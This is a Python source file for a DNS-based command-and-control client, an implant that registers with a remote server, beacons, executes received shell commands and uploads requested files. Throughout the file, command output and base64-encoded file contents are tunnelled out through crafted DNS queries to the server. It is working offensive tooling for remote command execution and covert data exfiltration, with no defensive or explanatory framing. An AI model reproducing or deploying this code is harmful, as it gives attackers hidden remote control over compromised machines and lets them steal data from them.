# === Imports ===
import os
import random
import socket
from base64 import b64encode
from signal import SIGINT, signal
from subprocess import TimeoutExpired, run
from threading import Thread
from time import sleep, time
from typing import Optional

from scapy.all import (DNS, DNSQR,  # Required for packet crafting/filtering
                       IP, UDP)

from config import (BEACON_INTERVAL, DNS_DOMAIN, DNS_PORT, DNS_SOURCE_PORT,
                    SERVER_IP, SNIFF_INTERFACE, TIMEOUT)
# === Own modules ===
from protocol import (MAX_DOMAIN_LENGTH, DNSSniffer, Flags,
                      calculate_max_payload_size, create_dns_query,
                      encode_dns_safe, extract_encoded_data_from_response,
                      fragment_data, get_dns_packet_info, is_dns_response,
                      pack_data, unpack_data)


# === DNSClient class ===
class DNSClient:
    """DNS-based C2 client: registers, beacons, executes commands, uploads files."""

    SLEEP_SLICE = 0.1  # small sleep granularity (seconds)

    def __init__(self) -> None:
        # Session & state
        self.session_id: int = 0
        self.running: bool = False
        self.in_transfer: bool = False

        # Networking
        self.server_ip: str = SERVER_IP
        self.response_socket: Optional[socket.socket] = None
        self.sniffer = DNSSniffer(
            filter_str=f"udp and port {DNS_SOURCE_PORT} and src {SERVER_IP}",
            interface=SNIFF_INTERFACE,
        )

        # Registration/response handshakes
        self.waiting_for_response: bool = False
        self.response_received: bool = False

        # Sizing
        self.max_payload_size: int = calculate_max_payload_size(DNS_DOMAIN)
        print(f"[+] Calculated max payload size: {self.max_payload_size} bytes")

        # Register response handler
        self.sniffer.add_handler(self._handle_server_response)

    # ---------- sockets / setup ----------

    def setup_response_socket(self) -> bool:
        """Bind UDP socket to the source port to avoid ICMP 'unreachable' noise."""
        try:
            self.response_socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            self.response_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.response_socket.bind(("0.0.0.0", DNS_SOURCE_PORT))
            print(f"[+] Response socket bound to port {DNS_SOURCE_PORT}")
            return True
        except Exception as e:
            print(f"[-] Error setting up response socket: {e}")
            return False

    # ---------- registration ----------

    def register(self) -> bool:
        """Register with the server to obtain a session ID."""
        print(f"[+] Attempting to register with server at {self.server_ip}:{DNS_PORT}...")

        if not self.setup_response_socket():
            print("[-] Failed to setup response socket")
            return False

        try:
            payload = pack_data(0, 0, Flags.REGISTRATION, "REGISTER")
            enc = encode_dns_safe(payload)

            # Use common query builder (handles label splitting & length safety)
            packet = create_dns_query(DNS_DOMAIN, "A", enc, self.server_ip)
            packet[UDP].sport = DNS_SOURCE_PORT
            packet[UDP].dport = DNS_PORT

            # Arm the wait flags and send
            self._arm_wait_for_response()
            self._send_packet(packet)
            print("[+] Registration DNS query sent, waiting for response...")

            # Wait for registration response with timeout
            start = time()
            while self.waiting_for_response and (time() - start) < TIMEOUT:
                sleep(self.SLEEP_SLICE)

            if self.response_received:
                print(f"[+] Registration successful! Session ID: {self.session_id}")
                return True

            print("[-] Registration timeout - no response from server")
            return False

        except KeyboardInterrupt:
            print("\n[!] Registration interrupted by user")
            return False
        except Exception as e:
            print(f"[-] Registration failed: {e}")
            return False

    # ---------- sniffer callback ----------
    def _handle_server_response(self, packet) -> None:
        """Process DNS responses coming from the C2 server."""
        try:
            if not is_dns_response(packet):
                return

            info = get_dns_packet_info(packet)
            if not info or info["src_ip"] != self.server_ip:
                return

            raw = extract_encoded_data_from_response(packet)
            if not raw:
                return

            proto = unpack_data(raw)
            if not proto:
                return

            sid, _, flg, data = proto

            # Registration handshake
            if self.waiting_for_response and (flg & Flags.REGISTRATION):
                if isinstance(data, (bytes, bytearray)) and data.startswith(b"SESSION_ID:"):
                    try:
                        self.session_id = int(data.split(b":", 1)[1])
                        self.response_received = True
                    except Exception:
                        pass
                self.waiting_for_response = False
                return

            # Regular commands (must match our session)
            if sid != self.session_id:
                return

            cmd_str = data.decode("utf-8") if isinstance(data, (bytes, bytearray)) else str(data)

            if cmd_str == "HEARTBEAT":
                print("[+] Acknowledgment received" if self.in_transfer else "[+] Heartbeat received")
                return

            print(f"[+] Received command: {cmd_str}")
            Thread(target=self.handle_command, args=(cmd_str,), daemon=True).start()

        except Exception as e:
            print(f"[-] Error handling server response: {e}")

    # ---------- beacon loop ----------
    def beacon(self) -> None:
        """Periodic beacon: check in, receive commands, and keep-alive."""
        print(f"[+] Starting beacon loop (interval: {BEACON_INTERVAL}s)")
        self.running = True

        seq = 0
        while self.running:
            try:
                if not self.in_transfer:
                    self._send_dns_query("BEACON")
                    seq = (seq + 1) % 65536

                self._sleep_interruptibly(BEACON_INTERVAL)

            except KeyboardInterrupt:
                print("\n[!] Stopping beacon...")
                break
            except Exception as e:
                print(f"[-] Beacon error: {e}")
                self._sleep_interruptibly(BEACON_INTERVAL)

        self.stop()

    # ---------- command execution ----------
    def handle_command(self, cmd: str) -> None:
        """Execute a single command and send its output (or request file upload)."""
        try:
            if cmd.startswith("upload "):
                fp = cmd[7:].strip()
                self.send_file(fp)
                return

            print(f"[+] Executing: {cmd}")
            out = self.execute_command(cmd)
            self.send_output(out if out else "Command executed (no output)")

        except Exception as e:
            msg = f"Error executing command: {e}"
            print(f"[-] {msg}")
            self.send_output(msg)

    def execute_command(self, cmd: str) -> str:
        """Run shell command with timeout; return combined stdout/stderr."""
        try:
            res = run(cmd, shell=True, capture_output=True, text=True, timeout=30)
            out = (res.stdout or "")
            if res.stderr:
                out += f"\nSTDERR:\n{res.stderr}"
            return out.strip()
        except TimeoutExpired:
            return "Command timed out"
        except Exception as e:
            return f"Execution error: {e}"

    # ---------- file transfer ----------
    def send_file(self, fp: str) -> None:
        """Read a file, base64-encode, and send to server (fragmented)."""
        try:
            if not os.path.exists(fp):
                self.send_output(f"Error: File '{fp}' not found")
                return

            size = os.path.getsize(fp)
            print(f"[+] Sending file: {fp} ({size} bytes)")

            with open(fp, "rb") as f:
                data = f.read()

            b64 = b64encode(data).decode("ascii")
            name = os.path.basename(fp)
            header = f"FILE_TRANSFER:{name}:{size}:{b64}"
            self.send_output(header)

        except Exception as e:
            msg = f"Error sending file '{fp}': {e}"
            print(f"[-] {msg}")
            self.send_output(msg)

    # ---------- output / fragmentation ----------
    def send_output(self, out: str) -> None:
        """Fragment large output and send sequentially."""
        try:
            frags = fragment_data(out, self.max_payload_size)
            print(f"[+] Sending output in {len(frags)} fragments (max payload: {self.max_payload_size} bytes)")

            for seq_num, (chunk, is_last) in enumerate(frags):
                flg = Flags.END if is_last else 0
                self.in_transfer = True
                ok = self._send_dns_query_fragment(chunk, seq_num, flg)
                if not ok:
                    print(f"[-] Failed to send fragment {seq_num}")
                    break
                if not is_last:
                    sleep(self.SLEEP_SLICE)

            self.in_transfer = False
            print("[+] Transmission complete")

        except Exception as e:
            print(f"[-] Error sending output: {e}")
            self.in_transfer = False

    # ---------- low-level senders ----------

    def _send_dns_query(self, data: str | bytes) -> bool:
        """Send a single A-query embedding the given payload."""
        try:
            payload = pack_data(self.session_id, 0, 0, data)
            enc = encode_dns_safe(payload)

            # Build query with safe label splitting and domain length handling
            packet = create_dns_query(DNS_DOMAIN, "A", enc, self.server_ip)
            packet[UDP].sport = DNS_SOURCE_PORT
            packet[UDP].dport = DNS_PORT

            return self._send_packet(packet)
        except Exception as e:
            print(f"[-] Error sending DNS query: {e}")
            return False

    def _send_dns_query_fragment(self, data: str | bytes, seq_num: int, flags: int) -> bool:
        """Send a single fragment (seq/flags) as a DNS query."""
        try:
            payload = pack_data(self.session_id, seq_num, flags, data)
            enc = encode_dns_safe(payload)

            packet = create_dns_query(DNS_DOMAIN, "A", enc, self.server_ip)
            packet[UDP].sport = DNS_SOURCE_PORT
            packet[UDP].dport = DNS_PORT

            return self._send_packet(packet)
        except Exception as e:
            print(f"[-] Error sending DNS query fragment {seq_num}: {e}")
            return False

    # ---------- utils ----------

    def _send_packet(self, packet) -> bool:
        """Send scapy packet using protocol helper."""
        try:
            # protocol.send_dns_packet imported via protocol.*; keep behavior consistent
            from protocol import \
                send_dns_packet  # local import to avoid circular surprises
            send_dns_packet(packet)
            return True
        except Exception as e:
            print(f"[-] Packet send error: {e}")
            return False

    def _arm_wait_for_response(self) -> None:
        """Enter waiting state for a single response."""
        self.waiting_for_response = True
        self.response_received = False

    def _sleep_interruptibly(self, total: float) -> None:
        """Sleep in small slices, honoring stop requests."""
        steps = int(max(total / self.SLEEP_SLICE, 1))
        for _ in range(steps):
            if not self.running:
                break
            sleep(self.SLEEP_SLICE)

    # ---------- shutdown ----------

    def stop(self) -> None:
        """Gracefully stop client & resources."""
        print("[!] Stopping client...")
        self.running = False
        self.sniffer.stop()
        if self.response_socket:
            try:
                self.response_socket.close()
                print("[+] Response socket closed")
            except Exception as e:
                print(f"[-] Error closing response socket: {e}")


# ---------- signal / main ----------
client_instance: Optional[DNSClient] = None


def signal_handler(signum, frame) -> None:
    """Handle Ctrl+C gracefully."""
    print("\n[!] Interrupt signal received...")
    if client_instance:
        client_instance.stop()
    exit(0)


def main() -> None:
    """Entrypoint: start sniffer, register, then beacon."""
    global client_instance
    print("=== DNS Client ===")
    print("Note: This requires root privileges to send/receive raw DNS packets\n")

    signal(SIGINT, signal_handler)

    client_instance = DNSClient()

    print("[+] Starting background DNS packet sniffer...")
    t = Thread(target=client_instance.sniffer.start_sniffing, daemon=True)
    t.start()
    sleep(1)  # give sniffer a moment to initialize

    if not client_instance.register():
        print("[-] Failed to register with server")
        return

    try:
        client_instance.beacon()
    except KeyboardInterrupt:
        print("\n[!] Client interrupted, shutting down...")
    except Exception as e:
        print(f"[-] Unexpected error: {e}")
    finally:
        if client_instance:
            client_instance.stop()
        print("[+] Client shutdown complete")


if __name__ == "__main__":
    # Root is required for raw packet operations
    if os.geteuid() != 0:
        print("[-] This script requires root privileges to send/receive raw packets")
        print("    Run with: sudo python3 client.py")
        exit(1)
    main()
